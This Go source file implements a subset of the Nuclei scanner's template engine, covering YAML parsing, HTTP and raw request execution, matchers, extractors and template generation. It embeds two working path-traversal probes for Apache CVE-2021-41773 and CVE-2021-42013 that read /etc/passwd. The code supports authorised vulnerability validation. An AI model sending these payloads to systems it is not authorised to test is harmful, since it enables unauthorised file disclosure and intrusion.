// Package nuclei implements a focused, safe subset of the Nuclei template
// engine (HTTP templates, status/word/regex/size matchers, regex/json/header
// extractors, raw requests, template generation and CVE template matching).
// It is intended for read-only n-day validation through the task's scope-gated
// egress client; it never writes to disk.
package nuclei

import (
	"bufio"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	"gopkg.in/yaml.v3"
)

type stringList []string

func (s *stringList) UnmarshalYAML(v *yaml.Node) error {
	if v.Kind == yaml.ScalarNode {
		raw := strings.TrimSpace(v.Value)
		if raw == "" {
			*s = nil
			return nil
		}
		if strings.Contains(raw, ",") {
			for _, p := range strings.Split(raw, ",") {
				if p = strings.TrimSpace(p); p != "" {
					*s = append(*s, p)
				}
			}
			return nil
		}
		*s = []string{raw}
		return nil
	}
	var out []string
	if err := v.Decode(&out); err != nil {
		return err
	}
	*s = out
	return nil
}

type intList []int

func (s *intList) UnmarshalYAML(v *yaml.Node) error {
	if v.Kind == yaml.ScalarNode {
		n, err := strconv.Atoi(strings.TrimSpace(v.Value))
		if err != nil {
			return err
		}
		*s = []int{n}
		return nil
	}
	var out []int
	if err := v.Decode(&out); err != nil {
		return err
	}
	*s = out
	return nil
}

type Info struct {
	Name        string     `yaml:"name" json:"name"`
	Author      stringList `yaml:"author" json:"author,omitempty"`
	Severity    string     `yaml:"severity" json:"severity,omitempty"`
	Description string     `yaml:"description" json:"description,omitempty"`
	Tags        stringList `yaml:"tags" json:"tags,omitempty"`
	Reference   stringList `yaml:"reference" json:"reference,omitempty"`
}

type Matcher struct {
	Type            string     `yaml:"type" json:"type"`
	Name            string     `yaml:"name" json:"name,omitempty"`
	Part            string     `yaml:"part" json:"part,omitempty"`
	Condition       string     `yaml:"condition" json:"condition,omitempty"`
	Status          intList    `yaml:"status" json:"status,omitempty"`
	Words           stringList `yaml:"words" json:"words,omitempty"`
	Regex           stringList `yaml:"regex" json:"regex,omitempty"`
	Size            intList    `yaml:"size" json:"size,omitempty"`
	Binary          stringList `yaml:"binary" json:"binary,omitempty"`
	Negative        bool       `yaml:"negative" json:"negative,omitempty"`
	CaseInsensitive bool       `yaml:"case-insensitive" json:"case_insensitive,omitempty"`
}

type Extractor struct {
	Type  string     `yaml:"type" json:"type"`
	Name  string     `yaml:"name" json:"name,omitempty"`
	Part  string     `yaml:"part" json:"part,omitempty"`
	Regex stringList `yaml:"regex" json:"regex,omitempty"`
	Group int        `yaml:"group" json:"group,omitempty"`
	JSON  stringList `yaml:"json" json:"json,omitempty"`
	KVal  stringList `yaml:"kval" json:"kval,omitempty"`
}

type HTTPRequest struct {
	Method            string            `yaml:"method" json:"method,omitempty"`
	Path              stringList        `yaml:"path" json:"path,omitempty"`
	Raw               stringList        `yaml:"raw" json:"raw,omitempty"`
	Headers           map[string]string `yaml:"headers" json:"headers,omitempty"`
	Body              string            `yaml:"body" json:"body,omitempty"`
	MatchersCondition string            `yaml:"matchers-condition" json:"matchers_condition,omitempty"`
	Matchers          []Matcher         `yaml:"matchers" json:"matchers,omitempty"`
	Extractors        []Extractor       `yaml:"extractors" json:"extractors,omitempty"`
	Redirects         *bool             `yaml:"redirects" json:"redirects,omitempty"`
	MaxRedirects      int               `yaml:"max-redirects" json:"max_redirects,omitempty"`
}

type Template struct {
	ID       string        `yaml:"id" json:"id"`
	Info     Info          `yaml:"info" json:"info"`
	HTTP     []HTTPRequest `yaml:"http" json:"http"`
	Requests []HTTPRequest `yaml:"requests" json:"-"`
}

// Result is one template request outcome.
type Result struct {
	TemplateID string              `json:"template_id"`
	Name       string              `json:"name,omitempty"`
	Severity   string              `json:"severity,omitempty"`
	Matched    bool                `json:"matched"`
	Matcher    string              `json:"matcher,omitempty"`
	Method     string              `json:"method"`
	URL        string              `json:"url"`
	Status     int                 `json:"status"`
	ElapsedMS  int64               `json:"elapsed_ms"`
	Evidence   string              `json:"evidence,omitempty"`
	Extracted  map[string][]string `json:"extracted,omitempty"`
	Error      string              `json:"error,omitempty"`
}

// Parse decodes a Nuclei YAML template.
func Parse(raw []byte) (*Template, error) {
	var t Template
	if err := yaml.Unmarshal(raw, &t); err != nil {
		return nil, fmt.Errorf("nuclei: parse template: %w", err)
	}
	if t.Requests != nil {
		t.HTTP = append(t.HTTP, t.Requests...)
		t.Requests = nil
	}
	if strings.TrimSpace(t.ID) == "" {
		return nil, errors.New("nuclei: template id is required")
	}
	if len(t.HTTP) == 0 {
		return nil, errors.New("nuclei: template has no http requests")
	}
	for i := range t.HTTP {
		h := &t.HTTP[i]
		if strings.TrimSpace(h.Method) == "" {
			h.Method = http.MethodGet
		}
		h.Method = strings.ToUpper(strings.TrimSpace(h.Method))
		if len(h.Path) == 0 && len(h.Raw) == 0 {
			return nil, fmt.Errorf("nuclei: template %s http[%d] has no path or raw", t.ID, i)
		}
	}
	return &t, nil
}

// LoadFile parses one template file.
func LoadFile(path string) (*Template, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	t, err := Parse(b)
	if err != nil {
		return nil, fmt.Errorf("%s: %w", path, err)
	}
	return t, nil
}

// LoadDir loads every .yaml/.yml template in a directory (non-recursive).
func LoadDir(dir string) ([]*Template, []error) {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil, []error{err}
	}
	var out []*Template
	var errs []error
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		ext := strings.ToLower(filepath.Ext(e.Name()))
		if ext != ".yaml" && ext != ".yml" {
			continue
		}
		t, err := LoadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			errs = append(errs, err)
			continue
		}
		out = append(out, t)
	}
	return out, errs
}

// LoadPath loads either a single template file or a directory of templates.
func LoadPath(path string) ([]*Template, []error) {
	st, err := os.Stat(path)
	if err != nil {
		return nil, []error{err}
	}
	if st.IsDir() {
		return LoadDir(path)
	}
	t, err := LoadFile(path)
	if err != nil {
		return nil, []error{err}
	}
	return []*Template{t}, nil
}

// MatchCVE returns templates whose id, tags, name, description or reference
// mentions cve (case-insensitive).
func MatchCVE(templates []*Template, cve string) []*Template {
	cve = strings.ToLower(strings.TrimSpace(cve))
	if cve == "" {
		return nil
	}
	var out []*Template
	for _, t := range templates {
		if t == nil {
			continue
		}
		parts := []string{t.ID, t.Info.Name, t.Info.Description}
		parts = append(parts, []string(t.Info.Tags)...)
		parts = append(parts, []string(t.Info.Reference)...)
		if strings.Contains(strings.ToLower(strings.Join(parts, " ")), cve) {
			out = append(out, t)
		}
	}
	return out
}

const builtinApacheTraversal = `id: CVE-2021-41773
info:
  name: Apache HTTP Server 2.4.49 Path Traversal
  author: artx
  severity: high
  description: Apache HTTP Server 2.4.49 path traversal and file disclosure via encoded path segments (CVE-2021-41773). Read-only probe for /etc/passwd.
  tags: cve,cve2021,apache,lfi,path-traversal
http:
  - method: GET
    path:
      - "{{BaseURL}}/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
      - "{{BaseURL}}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
    matchers-condition: and
    matchers:
      - type: status
        status: [200]
      - type: regex
        regex: ["root:[^:]*:0:0:"]
`

const builtinApacheTraversal2 = `id: CVE-2021-42013
info:
  name: Apache HTTP Server 2.4.49/2.4.50 Path Traversal (double encoded)
  author: artx
  severity: high
  description: Apache HTTP Server 2.4.49 and 2.4.50 allow double-encoded path traversal and file disclosure (CVE-2021-42013). Read-only probe for /etc/passwd.
  tags: cve,cve2021,apache,lfi,path-traversal
http:
  - method: GET
    path:
      - "{{BaseURL}}/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
      - "{{BaseURL}}/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
    matchers-condition: and
    matchers:
      - type: status
        status: [200]
      - type: regex
        regex: ["root:[^:]*:0:0:"]
`

// DefaultTemplates returns safe read-only built-in n-day detection templates.
func DefaultTemplates() []*Template {
	var out []*Template
	for _, raw := range []string{builtinApacheTraversal, builtinApacheTraversal2} {
		if t, err := Parse([]byte(raw)); err == nil {
			out = append(out, t)
		}
	}
	return out
}

func renderVars(s string, vars map[string]string, base *url.URL) string {
	if s == "" {
		return s
	}
	host := ""
	if base != nil {
		host = base.Hostname()
	}
	repl := map[string]string{
		"{{BaseURL}}": strings.TrimRight(baseString(base), "/"),
		"{{RootURL}}": strings.TrimRight(baseString(base), "/"),
		"{{Scheme}}": func() string {
			if base != nil {
				return base.Scheme
			}
			return ""
		}(),
		"{{Hostname}}": host,
		"{{Host}}":     host,
		"{{Port}}": func() string {
			if base == nil {
				return ""
			}
			if p := base.Port(); p != "" {
				return p
			}
			if base.Scheme == "https" {
				return "443"
			}
			return "80"
		}(),
		"{{Path}}": func() string {
			if base != nil {
				return base.Path
			}
			return ""
		}(),
	}
	for k, v := range repl {
		s = strings.ReplaceAll(s, k, v)
	}
	for k, v := range vars {
		s = strings.ReplaceAll(s, "{{"+k+"}}", v)
	}
	return s
}

func baseString(u *url.URL) string {
	if u == nil {
		return ""
	}
	return u.String()
}

func resolveURL(base *url.URL, raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return baseString(base)
	}
	if u, err := url.Parse(raw); err == nil && u.IsAbs() {
		return u.String()
	}
	if base == nil {
		return raw
	}
	return strings.TrimRight(baseString(base), "/") + "/" + strings.TrimLeft(raw, "/")
}

// Run executes a template against target and returns one Result per attempted
// request. The caller supplies a scope-gated HTTP client.
func Run(ctx context.Context, client *http.Client, tpl *Template, target string, vars map[string]string) []Result {
	if client == nil {
		client = &http.Client{Timeout: 20 * time.Second}
	}
	base, err := url.Parse(strings.TrimSpace(target))
	if err != nil || base.Scheme == "" || base.Host == "" {
		return []Result{{TemplateID: tpl.ID, Name: tpl.Info.Name, Severity: tpl.Info.Severity, Error: "invalid target URL"}}
	}
	var out []Result
	for _, hr := range tpl.HTTP {
		if len(hr.Raw) > 0 {
			for _, raw := range hr.Raw {
				out = append(out, runRaw(ctx, client, tpl, hr, raw, target, vars, base)...)
			}
			continue
		}
		for _, p := range hr.Path {
			rendered := renderVars(p, vars, base)
			u := resolveURL(base, rendered)
			method := renderVars(firstNonEmpty(hr.Method, http.MethodGet), vars, base)
			body := renderVars(hr.Body, vars, base)
			req, err := http.NewRequestWithContext(ctx, method, u, strings.NewReader(body))
			if err != nil {
				out = append(out, Result{TemplateID: tpl.ID, Name: tpl.Info.Name, Severity: tpl.Info.Severity, Method: method, URL: u, Error: err.Error()})
				continue
			}
			for k, v := range hr.Headers {
				req.Header.Set(renderVars(k, vars, base), renderVars(v, vars, base))
			}
			out = append(out, doTemplateRequest(ctx, client, tpl, hr, req, u, vars, base))
		}
	}
	return out
}

func runRaw(ctx context.Context, client *http.Client, tpl *Template, hr HTTPRequest, raw, target string, vars map[string]string, base *url.URL) []Result {
	rendered := renderVars(raw, vars, base)
	// Resolve relative request target lines against the target origin.
	lines := strings.Split(rendered, "\n")
	if len(lines) > 0 {
		parts := strings.Fields(strings.TrimRight(lines[0], "\r"))
		if len(parts) >= 2 && strings.HasPrefix(parts[1], "/") {
			lines[0] = strings.Replace(lines[0], parts[1], strings.TrimRight(baseString(base), "/")+parts[1], 1)
		}
	}
	rendered = strings.Join(lines, "\n")
	req, err := http.ReadRequest(bufio.NewReader(strings.NewReader(rendered)))
	if err != nil {
		return []Result{{TemplateID: tpl.ID, Name: tpl.Info.Name, Severity: tpl.Info.Severity, URL: target, Error: "raw request: " + err.Error()}}
	}
	u := req.URL.String()
	if !req.URL.IsAbs() {
		u = strings.TrimRight(baseString(base), "/") + "/" + strings.TrimLeft(req.URL.String(), "/")
	}
	bodyBytes, _ := io.ReadAll(req.Body)
	req2, err := http.NewRequestWithContext(ctx, req.Method, u, bytes.NewReader(bodyBytes))
	if err != nil {
		return []Result{{TemplateID: tpl.ID, Name: tpl.Info.Name, Severity: tpl.Info.Severity, Method: req.Method, URL: u, Error: err.Error()}}
	}
	for k, vs := range req.Header {
		for _, v := range vs {
			req2.Header.Add(k, v)
		}
	}
	for k, vs := range hr.Headers {
		req2.Header.Set(renderVars(k, vars, base), renderVars(vs, vars, base))
	}
	return []Result{doTemplateRequest(ctx, client, tpl, hr, req2, u, vars, base)}
}

func doTemplateRequest(ctx context.Context, client *http.Client, tpl *Template, hr HTTPRequest, req *http.Request, displayURL string, vars map[string]string, base *url.URL) Result {
	res := Result{TemplateID: tpl.ID, Name: tpl.Info.Name, Severity: tpl.Info.Severity, Method: req.Method, URL: displayURL}
	start := time.Now()
	resp, err := client.Do(req)
	res.ElapsedMS = time.Since(start).Milliseconds()
	if err != nil {
		res.Error = err.Error()
		return res
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	res.Status = resp.StatusCode
	body := string(raw)
	headerText := ""
	for k, vs := range resp.Header {
		for _, v := range vs {
			headerText += k + ": " + v + "\n"
		}
	}
	matched, matcherName, evidence := evalMatchers(resp, body, headerText, hr)
	res.Matched = matched
	res.Matcher = matcherName
	res.Evidence = evidence
	if len(hr.Extractors) > 0 {
		res.Extracted = map[string][]string{}
		for _, ex := range hr.Extractors {
			extract(resp, body, headerText, ex, res.Extracted)
		}
	}
	return res
}

func partText(part, body, headers string, resp *http.Response) string {
	switch strings.ToLower(strings.TrimSpace(part)) {
	case "header", "headers":
		return headers
	case "all":
		return headers + "\r\n" + body
	case "status":
		return strconv.Itoa(resp.StatusCode)
	case "body", "":
		return body
	}
	return body
}

func evalMatchers(resp *http.Response, body, headers string, hr HTTPRequest) (bool, string, string) {
	if len(hr.Matchers) == 0 {
		return true, "", fmt.Sprintf("HTTP %d (no matchers)", resp.StatusCode)
	}
	condition := strings.ToLower(strings.TrimSpace(hr.MatchersCondition))
	if condition == "" {
		condition = "or"
	}
	// Track per-matcher result; AND requires all, OR any.
	all := true
	any := false
	for i, m := range hr.Matchers {
		ok, ev := evalMatcher(resp, body, headers, m)
		if ok {
			any = true
		} else {
			all = false
		}
		name := m.Name
		if name == "" {
			name = fmt.Sprintf("%s#%d", m.Type, i)
		}
		if ok && condition != "and" {
			return true, name, ev
		}
		if condition == "and" && i == len(hr.Matchers)-1 && all {
			return true, "all", fmt.Sprintf("HTTP %d; all matchers passed", resp.StatusCode)
		}
	}
	if condition == "or" && any {
		return true, "", fmt.Sprintf("HTTP %d", resp.StatusCode)
	}
	return false, "", fmt.Sprintf("HTTP %d; %d matcher(s) failed", resp.StatusCode, len(hr.Matchers))
}

func evalMatcher(resp *http.Response, body, headers string, m Matcher) (bool, string) {
	text := partText(m.Part, body, headers, resp)
	ok := false
	typ := strings.ToLower(strings.TrimSpace(m.Type))
	cond := strings.ToLower(strings.TrimSpace(m.Condition))
	switch typ {
	case "status":
		for _, want := range m.Status {
			if resp.StatusCode == want {
				ok = true
				break
			}
		}
		return invert(ok, m.Negative), fmt.Sprintf("status=%d", resp.StatusCode)
	case "word":
		words := m.Words
		matches := 0
		for _, w := range words {
			w = renderVars(w, map[string]string{}, nil)
			hay := text
			if m.CaseInsensitive {
				hay = strings.ToLower(hay)
				w = strings.ToLower(w)
			}
			if strings.Contains(hay, w) {
				matches++
			}
		}
		if cond == "and" {
			ok = len(words) > 0 && matches == len(words)
		} else {
			ok = matches > 0
		}
		return invert(ok, m.Negative), fmt.Sprintf("word matches=%d/%d", matches, len(words))
	case "regex":
		matches := 0
		for _, re := range m.Regex {
			pat := re
			if m.CaseInsensitive {
				pat = "(?i)" + pat
			}
			compiled, err := regexp.Compile(pat)
			if err != nil {
				continue
			}
			if compiled.MatchString(text) {
				matches++
			}
		}
		if cond == "and" {
			ok = len(m.Regex) > 0 && matches == len(m.Regex)
		} else {
			ok = matches > 0
		}
		return invert(ok, m.Negative), fmt.Sprintf("regex matches=%d/%d", matches, len(m.Regex))
	case "size":
		for _, n := range m.Size {
			if len(body) == n {
				ok = true
				break
			}
		}
		return invert(ok, m.Negative), fmt.Sprintf("size=%d", len(body))
	case "binary":
		raw := []byte(text)
		for _, b64 := range m.Binary {
			want, err := base64.StdEncoding.DecodeString(strings.TrimSpace(b64))
			if err == nil && bytes.Contains(raw, want) {
				ok = true
				break
			}
		}
		return invert(ok, m.Negative), "binary"
	default:
		// Unknown matcher type fails closed for that matcher.
		return false, "unsupported matcher type " + typ
	}
}

func invert(ok, negative bool) bool {
	if negative {
		return !ok
	}
	return ok
}

func extract(resp *http.Response, body, headers string, ex Extractor, out map[string][]string) {
	name := strings.TrimSpace(ex.Name)
	if name == "" {
		name = ex.Type
	}
	typ := strings.ToLower(strings.TrimSpace(ex.Type))
	switch typ {
	case "regex":
		text := partText(ex.Part, body, headers, resp)
		group := ex.Group
		for _, re := range ex.Regex {
			compiled, err := regexp.Compile(re)
			if err != nil {
				continue
			}
			for _, m := range compiled.FindAllStringSubmatch(text, 20) {
				if group > 0 && group < len(m) {
					out[name] = append(out[name], m[group])
				} else if len(m) > 0 {
					out[name] = append(out[name], m[0])
				}
			}
		}
	case "json":
		var v any
		if json.Unmarshal([]byte(body), &v) != nil {
			return
		}
		for _, p := range ex.JSON {
			if got, ok := jsonPath(v, p); ok {
				out[name] = append(out[name], fmt.Sprint(got))
			}
		}
	case "kval":
		for _, h := range ex.KVal {
			if vals := resp.Header.Values(h); len(vals) > 0 {
				out[name] = append(out[name], vals...)
			}
		}
	}
}

func jsonPath(v any, path string) (any, bool) {
	parts := strings.Split(strings.TrimSpace(path), ".")
	cur := v
	for _, p := range parts {
		if p == "" {
			continue
		}
		m, ok := cur.(map[string]any)
		if !ok {
			return nil, false
		}
		cur, ok = m[p]
		if !ok {
			return nil, false
		}
	}
	return cur, true
}

func firstNonEmpty(vs ...string) string {
	for _, v := range vs {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func slug(s string) string {
	var b strings.Builder
	prevDash := false
	for _, r := range strings.ToLower(strings.TrimSpace(s)) {
		if (r >= 'a' && r <= 'z') || (r >= '0' && r <= '9') {
			b.WriteRune(r)
			prevDash = false
		} else if !prevDash && b.Len() > 0 {
			b.WriteByte('-')
			prevDash = true
		}
	}
	out := strings.Trim(b.String(), "-")
	if out == "" {
		return "generated-template"
	}
	if len(out) > 64 {
		out = strings.TrimRight(out[:64], "-")
	}
	return out
}

// GenerateFromCaptured creates a Nuclei YAML template from a captured HTTP
// request/response pair. When keyword is non-empty a body word matcher is used;
// otherwise the template matches the captured status code.
func GenerateFromCaptured(method, rawURL string, headers map[string]string, body string, status int, keyword, name string) (*Template, []byte, error) {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || u.Scheme == "" || u.Host == "" {
		return nil, nil, errors.New("nuclei: valid http(s) URL required")
	}
	if method == "" {
		method = http.MethodGet
	}
	method = strings.ToUpper(strings.TrimSpace(method))
	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	if u.RawQuery != "" {
		path += "?" + u.RawQuery
	}
	cleanHeaders := map[string]string{}
	for k, v := range headers {
		if strings.EqualFold(k, "Host") || strings.EqualFold(k, "Content-Length") || strings.EqualFold(k, "Connection") {
			continue
		}
		cleanHeaders[k] = v
	}
	if status <= 0 {
		status = 200
	}
	if strings.TrimSpace(name) == "" {
		name = "Generated " + method + " " + path
	}
	id := "generated-" + slug(method+"-"+path)
	tpl := &Template{
		ID: id,
		Info: Info{
			Name:        name,
			Author:      stringList{"artx"},
			Severity:    "info",
			Description: "Generated from captured HTTP evidence for differential validation.",
			Tags:        stringList{"generated", "captured"},
		},
		HTTP: []HTTPRequest{{
			Method:  method,
			Path:    stringList{"{{BaseURL}}" + path},
			Headers: cleanHeaders,
			Body:    body,
		}},
	}
	m := Matcher{Type: "status", Status: intList{status}}
	if strings.TrimSpace(keyword) != "" {
		m = Matcher{Type: "word", Words: stringList{keyword}}
		tpl.Info.Description += " Body keyword: " + keyword
	}
	tpl.HTTP[0].Matchers = []Matcher{m}
	yamlBytes, err := yaml.Marshal(tpl)
	if err != nil {
		return nil, nil, err
	}
	// Normalize through Parse so the YAML output is validated.
	parsed, err := Parse(yamlBytes)
	if err != nil {
		return nil, nil, err
	}
	return parsed, yamlBytes, nil
}

// MarshalYAML serializes a template.
func MarshalYAML(t *Template) ([]byte, error) {
	b, err := yaml.Marshal(t)
	if err != nil {
		return nil, err
	}
	return b, nil
}

// SortTemplates orders templates by id for deterministic output.
func SortTemplates(ts []*Template) {
	sort.Slice(ts, func(i, j int) bool { return ts[i].ID < ts[j].ID })
}
